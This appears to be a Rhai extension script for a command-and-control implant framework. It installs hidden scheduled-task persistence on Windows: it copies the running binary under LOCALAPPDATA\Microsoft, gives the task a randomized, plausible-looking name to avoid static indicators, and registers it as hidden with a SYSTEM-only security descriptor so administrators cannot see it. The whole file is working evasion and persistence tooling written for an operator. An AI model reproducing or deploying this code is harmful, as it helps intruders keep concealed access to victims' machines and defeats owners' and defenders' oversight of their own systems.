// extensions/persistence_shadowscheduler.rhai
//
//: ShadowScheduler-style hidden scheduled task
// persistence (ATT&CK T1053.005) with:
// - persistence naming randomization: the task name defaults to a
// random-but-plausible wordlist name (vendor x role x suffix) unless
// the operator pins one - a fixed name is a static IoC
// - COM ITaskService registration (Task Scheduler 2.0) with
// <Hidden>true</Hidden> and, on MSVC builds, a restrictive SDDL
// (SYSTEM-only read) so admin-level enumeration cannot see the task;
// MinGW builds fall back to schtasks /xml (hidden flag kept, SDDL
// NOT possible - the native helper output says which path ran)
// - persistence telemetry: the install is verified afterwards and the
// returned JSON reports installed / not-installed - never trusted
//
// Usage:
// extension load persist_shadow
// extension load persist_shadow <task_name>
//
// Windows only (the native helper reports an honest error elsewhere).
//
// Return JSON:
// { "result": "success"|"error",
// "task_name", "staged_binary", "install_detail",
// "telemetry": { "shadow_task": "installed"|"not-installed",
// "verify": "<raw verifier output>" } }

// ── Config ────────────────────────────────────────────────────────────
let TASK_NAME = "";
if args.len() > 0 {
    let a = args[0];
    a.trim();
    if a.len() > 0 { TASK_NAME = a; }
}
if TASK_NAME == "" {
    TASK_NAME = internal_persist_name();
    print_log("[shadow] randomized task name: " + TASK_NAME);
}

// ── Stage the binary at a stable, boring location ─────────────────────
let exe = internal_self_path();
if exe == "Unknown" {
    return "{\"result\":\"error\",\"detail\":\"could not resolve own path\"}";
}

let base = internal_env("LOCALAPPDATA");
if base == "Not Found" { base = internal_env("APPDATA"); }
if base == "Not Found" {
    return "{\"result\":\"error\",\"detail\":\"no LOCALAPPDATA/APPDATA\"}";
}

let dir = base + "\\Microsoft\\" + TASK_NAME;
let target = dir + "\\" + TASK_NAME + ".exe";

exec_os_timeout("cmd /c mkdir \"" + dir + "\"", 10);
exec_os_timeout("cmd /c copy /y \"" + exe + "\" \"" + target + "\"", 30);

// Existence read-back (no trusting exit codes).
let probe = exec_os_timeout("cmd /c if exist \"" + target + "\" (echo RCM_YES) else (echo RCM_NO)", 10);
let staged = probe.contains("RCM_YES");
if !staged {
    return "{\"result\":\"error\",\"detail\":\"failed to stage binary at " + target + "\"}";
}
print_log("[shadow] staged: " + target);

// ── Register the hidden task ───────────────────────────────────────────
let xml = internal_task_xml_hidden(target);
let install_result = internal_taskscheduler_hidden(TASK_NAME, xml);
print_log("[shadow] install: " + install_result);

// ── Telemetry: verify what actually landed ─────────────────────────────
// With the SDDL applied, a non-SYSTEM query of our own shadow task may be
// access-denied; the native verifier reports that as "installed".
let verify = internal_taskscheduler_query(TASK_NAME);
let installed = install_result.starts_with("OK:") && verify == "installed";

let state = if installed { "installed" } else { "not-installed" };

print_log("[shadow] telemetry: shadow_task=" + state + " verify=" + verify);

if installed {
    return "{\"result\":\"success\"," +
        "\"task_name\":\"" + TASK_NAME + "\"," +
        "\"staged_binary\":\"" + target + "\"," +
        "\"telemetry\":{\"shadow_task\":\"" + state + "\",\"verify\":\"" + verify + "\"}," +
        "\"cleanup_cmd\":\"shell schtasks /delete /f /tn " + TASK_NAME + "\"}";
}
return "{\"result\":\"error\"," +
    "\"task_name\":\"" + TASK_NAME + "\"," +
    "\"detail\":\"" + install_result + "\"," +
    "\"telemetry\":{\"shadow_task\":\"" + state + "\",\"verify\":\"" + verify + "\"}}";
